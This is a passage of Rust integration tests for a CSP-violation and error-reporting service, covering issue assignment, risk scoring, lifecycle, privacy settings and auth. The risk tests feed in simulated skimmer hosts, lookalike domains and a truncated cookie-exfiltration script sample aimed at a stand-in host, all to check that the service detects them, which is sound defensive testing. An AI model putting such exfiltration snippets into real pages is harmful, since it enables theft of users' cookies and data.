        let missing = "/api/projects/0/ownership";
        assert_eq!(api(addr, "PUT", missing, &cookie, empty).await.status, 404);
        let good = json!({
            "rules": format!("url:*/checkout* {anna}\ntags.team:shop {anna}"),
            "codeowners": "/src/ @org/web @org/other\n!x\n",
            "owners": { "@org/web": viewer_id, "@not-in-file": anna_id },
        });
        assert_eq!(put(&cookie, good).await.status, 204);
        let got = api(addr, "GET", &path, &viewer_c, Value::Null).await.json();
        assert_eq!(got["names"], json!(["@org/other", "@org/web"]));
        assert_eq!(got["owners"], json!({ "@org/web": viewer_id }));
        assert_eq!(got["ignored_lines"], json!([2]));

        // --- assigning
        let issue = async |kind: &str, page: &str, data: Value, assignee: Option<i64>| -> i64 {
            let ty = if data.is_null() { "csp" } else { "error" };
            let id: i64 = sqlx::query_scalar(
                "INSERT INTO issues (project_id, fingerprint, report_type, first_seen, last_seen, assignee_id)
                 VALUES ($1, $2, $3, now(), now(), $4) RETURNING id",
            )
            .bind(project)
            .bind(ingest::random_token(16).into_bytes())
            .bind(ty)
            .bind(assignee)
            .fetch_one(&db)
            .await
            .unwrap();
            if data.is_null() {
                sqlx::query(
                    "INSERT INTO reports (project_id, issue_id, format, disposition, directive, blocked_kind, document_host, document_path, raw)
                     VALUES ($1, $2, 'csp-report', 'enforce', 'img-src', 'host', 'shop.example.com', $3, '{}')",
                )
                .bind(project)
                .bind(id)
                .bind(page)
                .execute(&db)
                .await
                .unwrap();
            } else {
                sqlx::query(
                    "INSERT INTO events (project_id, issue_id, event_id, received_at, occurred_at, level, data)
                     VALUES ($1, $2, 'e', now(), now(), 'error', $3)",
                )
                .bind(project)
                .bind(id)
                .bind(data)
                .execute(&db)
                .await
                .unwrap();
            }
            sqlx::query(
                "INSERT INTO alert_events (project_id, kind, issue_id) VALUES ($1, $2, $3)",
            )
            .bind(project)
            .bind(kind)
            .bind(id)
            .execute(&db)
            .await
            .unwrap();
            id
        };
        let stack = |file: &str, in_app: bool, team: &str| {
            json!({ "tags": { "team": team }, "exception": { "values": [{ "stacktrace": {
                "frames": [{ "filename": file, "in_app": in_app }] } }] } })
        };
        let checkout = issue("issue.new", "/checkout/pay", Value::Null, None).await;
        // The same violation on another page a moment later is the same issue.
        sqlx::query(
            "INSERT INTO reports (project_id, issue_id, received_at, format, disposition, directive, blocked_kind, document_host, document_path, raw)
             VALUES ($1, $2, now() + interval '1 second', 'csp-report', 'enforce', 'img-src', 'host', 'shop.example.com', '/contact', '{}')",
        )
        .bind(project)
        .bind(checkout)
        .execute(&db)
        .await
        .unwrap();
        let other = issue("issue.new", "/about", Value::Null, None).await;
        let web = issue("issue.regressed", "", stack("src/a.ts", true, "x"), None).await;
        let vendor = issue("issue.new", "", stack("src/a.ts", false, "x"), None).await;
        let team = issue(
            "issue.escalating",
            "",
            stack("src/a.ts", true, "shop"),
            None,
        )
        .await;
        let taken = issue("issue.new", "/checkout", Value::Null, Some(viewer_id)).await;
        // An event that is no reason to assign.
        let risk = issue("issue.high_risk", "/checkout", Value::Null, None).await;

        dispatch_all(&db, &cfg, project).await;
        for (id, want, why) in [
            (checkout, Some(anna_id), "page URL"),
            (other, None, "no rule"),
            (web, Some(viewer_id), "CODEOWNERS"),
            (vendor, None, "not the application's own frame"),
            (team, Some(anna_id), "own rules win over CODEOWNERS"),
            (taken, Some(viewer_id), "never changes an assignee"),
            (risk, None, "high risk alone"),
        ] {
            let got: Option<i64> =
                sqlx::query_scalar("SELECT assignee_id FROM issues WHERE id = $1")
                    .bind(id)
                    .fetch_one(&db)
                    .await
                    .unwrap();
            assert_eq!(got, want, "{why}");
        }
    }

    /// Risk (ADR 0029): scored at ingest, only rises, alerts once, sorts, filters and merges.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn issue_risk_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let cfg = st.alerts.clone();
        let addr = spawn(st).await;
        let (name, pw) = new_user(&db, "admin", false).await;
        let cookie = login(addr, &name, &pw).await.cookie();
        let mut sent = 0;
        let mut report = async |directive: &str,
                                blocked: &str,
                                path: &str,
                                sample: &str,
                                policy: &str| {
            let body = json!({ "csp-report": {
                "document-uri": format!("https://shop.example.com{path}"), "blocked-uri": blocked,
                "effective-directive": directive, "violated-directive": directive,
                "original-policy": policy, "script-sample": sample,
            }});
            let r = send(
                addr,
                "POST",
                &format!("/r/{key}"),
                &[],
                body.to_string().as_bytes(),
            )
            .await;
            assert_eq!(r.status, 204, "{}", r.body);
            sent += 1;
            let sql = "SELECT count(*) FROM reports WHERE project_id = $1";
            assert_eq!(wait_for(&db, sql, project, sent).await, sent);
        };
        let risk = async |host: &str| {
            sqlx::query_as::<_, (i64, Option<String>, Vec<String>)>(
                "SELECT id, risk_level, risk_reasons FROM issues WHERE project_id = $1 AND blocked_host = $2 ORDER BY id LIMIT 1",
            )
            .bind(project)
            .bind(host)
            .fetch_one(&db)
            .await
            .unwrap()
        };
        // Other tests run the global dispatcher, which moves events to deliveries in one
        // transaction: count both. Nothing listens on the integration's port.
        sqlx::query(
            "WITH i AS (INSERT INTO integrations (name, kind, config, project_ids)
                        VALUES ('risk-' || $1, 'webhook', '{\"url\":\"http://127.0.0.1:9/\"}', ARRAY[$1]) RETURNING id),
                  r AS (INSERT INTO alert_rules (project_id, name, trigger)
                        VALUES ($1, 'risk', 'issue.high_risk') RETURNING id)
             INSERT INTO alert_rule_targets (rule_id, integration_id) SELECT r.id, i.id FROM r, i",
        )
        .bind(project)
        .execute(&db)
        .await
        .unwrap();
        let alerts = "SELECT (SELECT count(*) FROM alert_events WHERE project_id = $1 AND kind = 'issue.high_risk')
            + (SELECT coalesce(sum((d.message->>'total')::bigint), 0)::bigint FROM alert_deliveries d
               JOIN alert_rules r ON r.id = d.rule_id WHERE r.project_id = $1)";

        // The skimmer is medium on the start page and high once it is seen on the checkout.
        let skimmer = "https://cdn-analytics-stats.xyz/c.php";
        report("connect-src", skimmer, "/", "", "").await;
        let (skimmer_id, level, reasons) = risk("cdn-analytics-stats.xyz").await;
        assert_eq!(level.as_deref(), Some("medium"), "{reasons:?}");
        assert_eq!(scalar(&db, alerts, project).await, 0);
        // A forged policy that allows the host does not hide it.
        report(
            "connect-src",
            skimmer,
            "/checkout",
            "",
            "img-src cdn-analytics-stats.xyz",
        )
        .await;
        let (_, level, mut reasons) = risk("cdn-analytics-stats.xyz").await;
        reasons.sort();
        assert_eq!(level.as_deref(), Some("high"));
        assert_eq!(
            reasons,
            ["new-host", "sensitive-page:checkout", "suspicious-tld:xyz"]
        );
        report("connect-src", skimmer, "/checkout", "", "").await;
        assert_eq!(scalar(&db, alerts, project).await, 1, "one alert per issue");

        report(
            "script-src-elem",
            "inline",
            "/search",
            "fetch('//xss-probe.top/c?d='+document.co",
            "",
        )
        .await;
        assert_eq!(risk("").await.1.as_deref(), Some("high"));
        assert_eq!(scalar(&db, alerts, project).await, 2);

        report(
            "script-src-elem",
            "https://js.stripe.com/v3/",
            "/checkout",
            "",
            "",
        )
        .await;
        assert_eq!(risk("js.stripe.com").await.1.as_deref(), Some("medium"));
        report(
            "img-src",
            "https://cdn.example.com/a.png",
            "/checkout",
            "",
            "",
        )
        .await;
        let own = risk("cdn.example.com").await;
        assert_eq!(own.1.as_deref(), Some("low"));
        assert!(!own.2.contains(&"new-host".to_owned()), "{:?}", own.2);

        // An issue from before the upgrade: no risk until its next report, its host is not new.
        sqlx::query("UPDATE issues SET risk_level = NULL, risk_reasons = '{}' WHERE id = $1")
            .bind(own.0)
            .execute(&db)
            .await
            .unwrap();

        let list = async |body: Value| {
            let mut b = json!({ "project": project });
            b.as_object_mut()
                .unwrap()
                .extend(body.as_object().unwrap().clone());
            let r = api(addr, "POST", "/api/issues", &cookie, b).await;
            assert_eq!(r.status, 200, "{}", r.body);
            r.json()["items"]
                .as_array()
                .unwrap()
                .iter()
                .map(|i| i["risk_level"].as_str().unwrap_or("none").to_owned())
                .collect::<Vec<_>>()
        };
        assert_eq!(
            list(json!({ "sort": "risk" })).await,
            ["high", "high", "medium", "none"]
        );
        assert_eq!(list(json!({ "risk": ["medium"] })).await, ["medium"]);
        assert_eq!(list(json!({})).await.len(), 4, "old clients send no risk");

        // An archived issue rises without an alert.
        report("script-src-elem", "https://quiet.net/a.js", "/", "", "").await;
        let quiet = risk("quiet.net").await;
        assert_eq!(quiet.1.as_deref(), Some("low"));
        sqlx::query("UPDATE issues SET status = 'archived' WHERE id = $1")
            .bind(quiet.0)
            .execute(&db)
            .await
            .unwrap();
        report(
            "script-src-elem",
            "https://quiet.net/a.js",
            "/",
            "new Image().src='//x'",
            "",
        )
        .await;
        assert_eq!(risk("quiet.net").await.1.as_deref(), Some("high"));
        assert_eq!(scalar(&db, alerts, project).await, 2);

        // Merge: highest level, all reasons, no alert.
        report("script-src-elem", "https://examp1e.com/a.js", "/", "", "").await;
        let fake = risk("examp1e.com").await;
        assert!(
            fake.2.contains(&"lookalike:example.com".to_owned()),
            "{:?}",
            fake.2
        );
        assert_eq!(scalar(&db, alerts, project).await, 3);
        // The merge deletes issues, and queued alerts of deleted issues are dropped.
        dispatch_all(&db, &cfg, project).await;
        let into = risk("js.stripe.com").await.0;
        let path = format!("/api/issues/{into}/merge");
        let r = api(
            addr,
            "POST",
            &path,
            &cookie,
            json!({ "ids": [fake.0, skimmer_id] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let merged = risk("js.stripe.com").await;
        assert_eq!(merged.1.as_deref(), Some("high"));
        for want in [
            "sensitive-page:checkout",
            "suspicious-tld:xyz",
            "lookalike:example.com",
        ] {
            assert!(merged.2.contains(&want.to_owned()), "{:?}", merged.2);
        }
        report("connect-src", skimmer, "/checkout", "", "").await;
        assert_eq!(scalar(&db, alerts, project).await, 3);

        // A forged policy in the very first report holds the level down only until a real one.
        let forged = "https://forged.top/a.js";
        report(
            "script-src-elem",
            forged,
            "/checkout",
            "",
            "img-src forged.top",
        )
        .await;
        assert_eq!(risk("forged.top").await.1.as_deref(), Some("low"));
        report(
            "script-src-elem",
            forged,
            "/checkout",
            "",
            "script-src 'self'",
        )
        .await;
        let real = risk("forged.top").await;
        assert_eq!(real.1.as_deref(), Some("high"), "{:?}", real.2);
        assert_eq!(scalar(&db, alerts, project).await, 4);

        // Reports without a policy (integrity reports never have one) do not confirm it either.
        let bare = "https://bare.top/a.js";
        report("script-src-elem", bare, "/checkout", "", "img-src bare.top").await;
        assert_eq!(risk("bare.top").await.1.as_deref(), Some("low"));
        report("script-src-elem", bare, "/checkout", "", "").await;
        assert_eq!(risk("bare.top").await.1.as_deref(), Some("high"));
        // Sensitive pages: defaults for every project, changed by admins, checked.
        let ppath = format!("/api/projects/{project}");
        let patch = async |v: Value| api(addr, "PATCH", &ppath, &cookie, v).await.status;
        assert_eq!(patch(json!({ "sensitive_paths": ["a/b"] })).await, 400);
        assert_eq!(patch(json!({ "sensitive_paths": [" Cart "] })).await, 204);
        assert_eq!(
            patch(json!({ "name": "IT" })).await,
            204,
            "old clients send no paths"
        );
        report("script-src-elem", "https://late.net/a.js", "/cart", "", "").await;
        assert!(
            risk("late.net")
                .await
                .2
                .contains(&"sensitive-page:cart".to_owned())
        );
        // Many forged policies in one batch cannot push the real one past the limit.
        let flood: Vec<Value> = (0..12)
            .map(|n| {
                let policy = if n < 11 { format!("img-src flood.top; x{n}") } else { "script-src 'self'".into() };
                json!({ "type": "csp-violation", "age": 1, "url": "https://shop.example.com/cart", "body": {
                    "documentURL": "https://shop.example.com/cart", "blockedURL": "https://flood.top/a.js",
                    "effectiveDirective": "script-src-elem", "disposition": "enforce", "originalPolicy": policy,
                }})
            })
            .collect();
        let body = Value::Array(flood).to_string();
        let r = send(addr, "POST", &format!("/r/{key}"), &[], body.as_bytes()).await;
        assert_eq!(r.status, 204, "{}", r.body);
        let done =
            "SELECT count(*) FROM reports WHERE project_id = $1 AND blocked_host = 'flood.top'";
        assert_eq!(wait_for(&db, done, project, 12).await, 12);
        let flood = risk("flood.top").await;
        assert_eq!(flood.1.as_deref(), Some("high"), "{:?}", flood.2);
        writer.abort();
    }

    /// Lifecycle for every issue type (ADR 0013) through the API: resolve in next release,
    /// archive until N more events, priority, assignee and merge (errors and CSP).
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn issue_lifecycle_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey.clone(),
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let (analyst, pw) = new_user(&db, "analyst", false).await;
        let (viewer, vpw) = new_user(&db, "viewer", false).await;
        let cookie = login(addr, &analyst, &pw).await.cookie();
        let viewer_c = login(addr, &viewer, &vpw).await.cookie();
        let path = format!("/api/{project}/envelope/?sentry_key={key}");
        let post = |body: Vec<u8>| {
            let path = path.clone();
            async move {
                let r = send(
                    addr,
                    "POST",
                    &path,
                    &[("Content-Type", "text/plain")],
                    &body,
                )
                .await;
                assert_eq!(r.status, 200, "{}", r.body);
            }
        };
        let count = |n: i64| {
            let db = db.clone();
            async move {
                let sql = "SELECT count(*) FROM events WHERE project_id = $1";
                assert_eq!(wait_for(&db, sql, project, n).await, n);
            }
        };
        let status = |id: i64| {
            let db = db.clone();
            async move {
                sqlx::query_scalar::<_, String>("SELECT status FROM issues WHERE id = $1")
                    .bind(id)
                    .fetch_one(&db)
                    .await
                    .unwrap()
            }
        };
        let patch = |id: i64, body: Value| {
            let cookie = cookie.clone();
            async move {
                api(addr, "PATCH", &format!("/api/issues/{id}"), &cookie, body)
                    .await
                    .status
            }
        };

        post(error_envelope("TypeError", "x of 1", "addItem", "shop@1")).await;
        count(1).await;
        let list = api(
            addr,
            "POST",
            "/api/issues",
            &viewer_c,
            json!({ "project": project, "report_type": "error", "level": ["error"] }),
        )
        .await
        .json();
        assert_eq!(list["items"].as_array().unwrap().len(), 1, "{list}");
        let item = &list["items"][0];
        assert_eq!(item["title"], "TypeError: x of <int>");
        assert_eq!(item["culprit"], "app/cart.js in addItem");
        assert_eq!(item["reporters"], 1, "users affected");
        let id = item["id"].as_i64().unwrap();
        // Strict project: the e-mail never reaches the database.
        let leaked: i64 = sqlx::query_scalar(
            "SELECT count(*) FROM events WHERE project_id = $1 AND data::text LIKE '%anna%'",
        )
        .bind(project)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(leaked, 0);

        // Resolved in the next release: the same release does not reopen it, a new one does.
        assert_eq!(
            patch(id, json!({ "status": "resolved", "next_release": true })).await,
            204
        );
        post(error_envelope("TypeError", "x of 2", "addItem", "shop@1")).await;
        count(2).await;
        assert_eq!(status(id).await, "resolved");
        post(error_envelope("TypeError", "x of 3", "addItem", "shop@2")).await;
        count(3).await;
        assert_eq!(status(id).await, "regressed");

        // Archived until two more events.
        assert_eq!(
            patch(id, json!({ "status": "archived", "archive_count": 2 })).await,
            204
        );
        post(error_envelope("TypeError", "x of 4", "addItem", "shop@2")).await;
        count(4).await;
        assert_eq!(status(id).await, "archived");
        post(error_envelope("TypeError", "x of 5", "addItem", "shop@2")).await;
        count(5).await;
        assert_eq!(status(id).await, "regressed");
        assert_eq!(
            patch(
                id,
                json!({ "status": "archived", "archive_until": "2000-01-01T00:00:00Z" })
            )
            .await,
            400
        );
        assert_eq!(patch(id, json!({ "status": "regressed" })).await, 400);

        // Detail view: tag distribution, events newest first, one event by id.
        let get = |path: String| {
            let viewer_c = viewer_c.clone();
            async move { api(addr, "GET", &path, &viewer_c, Value::Null).await }
        };
        let detail = get(format!("/api/issues/{id}")).await.json();
        let release = detail["tags"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["key"] == "release")
            .cloned()
            .unwrap_or_default();
        assert_eq!(release["total"], 5, "{detail}");
        assert_eq!(
            release["values"],
            json!([{ "value": "shop@2", "count": 3 }, { "value": "shop@1", "count": 2 }])
        );
        assert_eq!(detail["samples"], json!([]));
        let events = get(format!("/api/issues/{id}/events")).await.json();
        let items = events["items"].as_array().unwrap();
        assert_eq!(items.len(), 5, "{events}");
        assert_eq!(items[0]["message"], "x of 5");
        assert_eq!(items[0]["release"], "shop@2");
        let later = get(format!("/api/issues/{id}/events?offset=4"))
            .await
            .json();
        assert_eq!(later["items"][0]["message"], "x of 1");
        let first = get(format!("/api/events/{}", items[4]["id"])).await.json();
        assert_eq!(first["issue_id"], id);
        assert_eq!(first["data"]["exception"]["values"][0]["value"], "x of 1");
        assert_eq!(get("/api/events/0".into()).await.status, 404);

        // Priority by hand, assignee set and cleared; viewers may not change anything.
        assert_eq!(patch(id, json!({ "priority": "low" })).await, 204);
        let me: i64 = sqlx::query_scalar("SELECT id FROM users WHERE username = $1")
            .bind(&analyst)
            .fetch_one(&db)
            .await
            .unwrap();
        assert_eq!(patch(id, json!({ "assignee_id": me })).await, 204);
        assert_eq!(patch(id, json!({ "assignee_id": -1 })).await, 400);
        let mine = api(
            addr,
            "POST",
            "/api/issues",
            &cookie,
            json!({ "project": project, "assigned_to_me": true }),
        )
        .await
        .json();
        assert_eq!(mine["items"][0]["id"], id);
        assert_eq!(mine["items"][0]["priority"], "low");
        assert_eq!(patch(id, json!({ "assignee_id": null })).await, 204);
        let row: (String, bool, Option<i64>) = sqlx::query_as(
            "SELECT priority, priority_manual, assignee_id FROM issues WHERE id = $1",
        )
        .bind(id)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(row, ("low".into(), true, None));
        let r = api(
            addr,
            "PATCH",
            &format!("/api/issues/{id}"),
            &viewer_c,
            json!({ "priority": "high" }),
        )
        .await;
        assert_eq!(r.status, 403);
        let people = api(addr, "GET", "/api/issues/assignees", &viewer_c, Value::Null)
            .await
            .json();
        assert!(
            people
                .as_array()
                .unwrap()
                .iter()
                .any(|p| p["username"] == analyst.as_str())
        );

        // Merge: another bug joins the first; its next event counts there.
        post(error_envelope("RangeError", "bad", "checkout", "shop@2")).await;
        count(6).await;
        let other: i64 = sqlx::query_scalar(
            "SELECT id FROM issues WHERE project_id = $1 AND title = 'RangeError: bad'",
        )
        .bind(project)
        .fetch_one(&db)
        .await
        .unwrap();
        let r = api(
            addr,
            "POST",
            &format!("/api/issues/{id}/merge"),
            &cookie,
            json!({ "ids": [other] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        post(error_envelope("RangeError", "bad", "checkout", "shop@2")).await;
        count(7).await;
        let issues: Vec<(i64, i64)> =
            sqlx::query_as("SELECT id, report_count FROM issues WHERE project_id = $1")
                .bind(project)
                .fetch_all(&db)
                .await
                .unwrap();
        assert_eq!(issues, vec![(id, 7)]);

        // CSP issues merge too: the merged fingerprint keeps landing on the target.
        for body in [
            &include_bytes!("../tests/fixtures/chrome-legacy-host.json")[..],
            include_bytes!("../tests/fixtures/chrome-legacy-inline.json"),
        ] {
            let r = send(
                addr,
                "POST",
                &format!("/r/{key}"),
                &[("Content-Type", "application/csp-report")],
                body,
            )
            .await;
            assert_eq!(r.status, 204);
        }
        let csp = "SELECT count(*) FROM issues WHERE project_id = $1 AND report_type = 'csp'";
        assert_eq!(wait_for(&db, csp, project, 2).await, 2);
        let ids: Vec<i64> = sqlx::query_scalar(
            "SELECT id FROM issues WHERE project_id = $1 AND report_type = 'csp' ORDER BY id",
        )
        .bind(project)
        .fetch_all(&db)
        .await
        .unwrap();
        let r = api(
            addr,
            "POST",
            &format!("/api/issues/{}/merge", ids[0]),
            &cookie,
            json!({ "ids": [id] }),
        )
        .await;
        assert_eq!(r.status, 400, "types do not mix");
        let r = api(
            addr,
            "POST",
            &format!("/api/issues/{}/merge", ids[0]),
            &cookie,
            json!({ "ids": [ids[1]] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let r = send(
            addr,
            "POST",
            &format!("/r/{key}"),
            &[("Content-Type", "application/csp-report")],
            include_bytes!("../tests/fixtures/chrome-legacy-inline.json"),
        )
        .await;
        assert_eq!(r.status, 204);
        let merged = "SELECT count(*) FROM reports WHERE project_id = $1";
        assert_eq!(wait_for(&db, merged, project, 3).await, 3);
        let after: Vec<(i64, i64)> = sqlx::query_as(
            "SELECT id, report_count FROM issues WHERE project_id = $1 AND report_type = 'csp'",
        )
        .bind(project)
        .fetch_all(&db)
        .await
        .unwrap();
        assert_eq!(after, vec![(ids[0], 3)]);
        let merges: i64 = sqlx::query_scalar(
            "SELECT count(*) FROM audit_log WHERE action = 'issue.merge' AND target IN ($1, $2)",
        )
        .bind(id.to_string())
        .bind(ids[0].to_string())
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(merges, 2);

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// Privacy level per project (ADR 0015): admins only, validated, audited.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn privacy_level_admin_only_and_audited() {
        let (db, valkey) = deps().await;
        let (project, _) = new_project(&db).await;
        let addr = spawn(state(db.clone(), valkey).0).await;
        let (admin, pw) = new_user(&db, "admin", false).await;
        let (analyst, apw) = new_user(&db, "analyst", false).await;
        let admin = login(addr, &admin, &pw).await.cookie();
        let analyst = login(addr, &analyst, &apw).await.cookie();
        let path = format!("/api/projects/{project}");

        let level = || async {
            sqlx::query_scalar::<_, String>("SELECT privacy_level FROM projects WHERE id = $1")
                .bind(project)
                .fetch_one(&db)
                .await
                .unwrap()
        };
        assert_eq!(level().await, "strict");
        let set = |v: &'static str| json!({ "privacy_level": v });
        assert_eq!(
            api(addr, "PATCH", &path, &analyst, set("identified"))
                .await
                .status,
            403
        );
        assert_eq!(
            api(addr, "PATCH", &path, &admin, set("everything"))
                .await
                .status,
            400
        );
        assert_eq!(
            api(addr, "PATCH", &path, &admin, set("identified"))
                .await
                .status,
            204
        );
        assert_eq!(level().await, "identified");
        // Other updates keep it.
        let r = api(addr, "PATCH", &path, &admin, json!({ "name": "Renamed" })).await;
        assert_eq!(r.status, 204);
        assert_eq!(level().await, "identified");
        let listed = api(addr, "GET", "/api/projects", &analyst, Value::Null)
            .await
            .json();
        let ours = listed["projects"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["id"] == project)
            .unwrap()
            .clone();
        assert_eq!(ours["privacy_level"], "identified");
        let audited = "SELECT count(*) FROM audit_log WHERE action = 'project.update' AND target = $1::text AND details->>'privacy_level' = 'identified'";
        assert_eq!(wait_for(&db, audited, project, 1).await, 1);

        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// Login, roles, CSRF, brute-force lock, and every analytics endpoint against real data.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn auth_and_api_end_to_end() {
        let (db, valkey) = deps().await;
        // All logins come from 127.0.0.1: start without the IP lock of an earlier run.
        let _: () = redis::cmd("DEL")
            .arg("login:fail:ip:127.0.0.1")
            .arg("login:lock:ip:127.0.0.1")
            .query_async(&mut valkey.clone())
            .await
            .unwrap();
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let blobs = st.blobs.clone();
        let addr = spawn(st).await;
        for body in [
            &include_bytes!("../tests/fixtures/chrome-legacy-host.json")[..],
            include_bytes!("../tests/fixtures/chrome-reports-api.json"),
            include_bytes!("../tests/fixtures/firefox-extension.json"),
        ] {
            assert_eq!(
                send(addr, "POST", &format!("/r/{key}?env=staging"), &[], body)
                    .await
                    .status,
                204
            );
        }
        assert_eq!(
            wait_for(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1",
                project,
                4
            )
            .await,
            4
        );

        // --- auth
        assert_eq!(
            send(addr, "GET", "/api/auth/me", &[], b"").await.status,
            401
        );
        let (admin, admin_pw) = new_user(&db, "admin", false).await;
        let (viewer, viewer_pw) = new_user(&db, "viewer", false).await;
        let (fresh, fresh_pw) = new_user(&db, "analyst", true).await;
        assert_eq!(login(addr, &admin, "wrong-password").await.status, 401);
        let r = login(addr, &admin, &admin_pw).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert!(
            r.head.contains("__Host-Http-session=")
                && !r.head.to_ascii_lowercase().contains("max-age"),
            "session cookie, not persistent: {}",
            r.head
        );
        let admin_c = r.cookie();
        assert_eq!(
            api(addr, "GET", "/api/auth/me", &admin_c, Value::Null)
                .await
                .json()["role"],
            "admin"
        );
        let viewer_c = login(addr, &viewer, &viewer_pw).await.cookie();
        // Forced password change blocks everything else until done.
        let fresh_c = login(addr, &fresh, &fresh_pw).await.cookie();
        assert_eq!(
            api(
                addr,
                "POST",
                "/api/issues",
                &fresh_c,
                json!({ "project": project })
            )
            .await
            .status,
            403
        );
        let weak = api(
            addr,
            "POST",
            "/api/auth/password",
            &fresh_c,
            json!({ "current": fresh_pw, "new": "password1234" }),
        )
        .await;
        assert_eq!(weak.status, 400);
        let changed = api(
            addr,
            "POST",
            "/api/auth/password",
            &fresh_c,
            json!({ "current": fresh_pw, "new": "Velvet-Orbit-Canyon-42" }),
        )
        .await;
        assert_eq!(changed.status, 200, "{}", changed.body);
        assert_eq!(
            api(
                addr,
                "POST",
                "/api/issues",
                &fresh_c,
                json!({ "project": project })
            )
            .await
            .status,
            200
        );

        // Roles.
        let np = json!({ "slug": format!("p-{}", ingest::random_token(6).to_lowercase()), "name": "Neu", "allowed_hosts": ["*.example.com"] });
        assert_eq!(
            api(addr, "POST", "/api/projects", &viewer_c, np.clone())
                .await
                .status,
            403
        );
        let created = api(addr, "POST", "/api/projects", &admin_c, np).await;
        assert_eq!(created.status, 200, "{}", created.body);
        let created_id = created.json()["id"].as_i64().unwrap();
        assert_eq!(
            api(addr, "GET", "/api/users", &viewer_c, Value::Null)
                .await
                .status,
            403
        );
        let users = api(addr, "POST", "/api/users", &admin_c, json!({ "username": format!("n-{}", ingest::random_token(6).to_lowercase()), "role": "viewer" })).await;
        assert!(users.json()["temporary_password"].as_str().unwrap().len() == 16);

        // CSRF: a write from a foreign origin is refused even with a valid session.
        let csrf = send(
            addr,
            "POST",
            "/api/views",
            &[("Cookie", &admin_c), ("Origin", "https://evil.example")],
            b"{}",
        )
        .await;
        assert_eq!(csrf.status, 403);

        // --- analytics
        let now = chrono::Utc::now();
        let scope = |filter: Value| json!({ "project": project, "from": now - chrono::TimeDelta::hours(1), "to": now + chrono::TimeDelta::minutes(1), "filter": filter, "live": true });
        let k = api(
            addr,
            "POST",
            "/api/query/kpis",
            &viewer_c,
            scope(json!({"and": []})),
        )
        .await;
        assert_eq!(k.status, 200, "{}", k.body);
        let kv = k.json();
        assert_eq!(kv["current"]["reports"], 4);
        assert_eq!(kv["current"]["noise"], 1);
        assert_eq!(kv["current"]["reporters"], 1);
        let no_noise = json!({"field": "is_noise", "op": "eq", "value": false});
        let ts = api(
            addr,
            "POST",
            "/api/query/timeseries",
            &viewer_c,
            scope(no_noise.clone()),
        )
        .await
        .json();
        assert_eq!(
            ts["total"]
                .as_array()
                .unwrap()
                .iter()
                .map(|v| v.as_i64().unwrap())
                .sum::<i64>(),
            3,
            "{ts}"
        );
        assert_eq!(ts["source"], "minute");
        let top = api(
            addr,
            "POST",
            "/api/query/topn",
            &viewer_c,
            json!({ "field": "blocked_host", "limit": 5 })
                .as_object()
                .unwrap()
                .clone()
                .into_iter()
                .chain(scope(no_noise.clone()).as_object().unwrap().clone())
                .collect::<serde_json::Map<_, _>>()
                .into(),
        )
        .await
        .json();
        assert!(
            top.as_array()
                .unwrap()
                .iter()
                .any(|r| r["value"] == "evil.example.net"),
            "{top}"
        );
        // Raw-only field and a tag filter go to the reports table.
        let raw_top = api(addr, "POST", "/api/query/topn", &viewer_c, {
            let mut v = scope(json!({"field": "env", "op": "eq", "value": "staging"}));
            v["field"] = json!("document_path");
            v
        })
        .await;
        assert_eq!(raw_top.status, 200, "{}", raw_top.body);
        assert!(
            raw_top.json()[0]["reporters"].as_i64().is_some(),
            "{}",
            raw_top.body
        );
        let facet = api(addr, "POST", "/api/facets/browser", &viewer_c, {
            let mut v = scope(json!({"field": "browser", "op": "in", "value": ["Chrome"]}));
            v["q"] = json!("");
            v
        })
        .await
        .json();
        assert!(
            facet.as_array().unwrap().len() >= 2,
            "own condition must not narrow the pick list: {facet}"
        );
        let tag = api(
            addr,
            "POST",
            "/api/reports",
            &viewer_c,
            scope(json!({"field": "tag.team", "op": "exists"})),
        )
        .await;
        assert_eq!(tag.status, 200, "{}", tag.body);
        let list = api(addr, "POST", "/api/reports", &viewer_c, {
            let mut v = scope(json!({"and": []}));
            v["limit"] = json!(2);
            v
        })
        .await
        .json();
        assert_eq!(list["items"].as_array().unwrap().len(), 2);
        let page2 = api(addr, "POST", "/api/reports", &viewer_c, {
            let mut v = scope(json!({"and": []}));
            v["limit"] = json!(2);
            v["cursor"] = list["next"].clone();
            v
        })
        .await
        .json();
        assert_eq!(page2["items"].as_array().unwrap().len(), 2);
        assert_ne!(list["items"][0]["id"], page2["items"][0]["id"]);
        let id = list["items"][0]["id"].as_i64().unwrap();
        let detail = api(
            addr,
            "GET",
            &format!("/api/reports/{id}"),
            &viewer_c,
            Value::Null,
        )
        .await
        .json();
        assert_eq!(detail["env"], "staging");
        assert!(
            detail["policy"]
                .as_str()
                .is_some_and(|p| p.contains("default-src")),
            "{detail}"
        );
        let csv = api(
            addr,
            "POST",
            "/api/reports/export",
            &viewer_c,
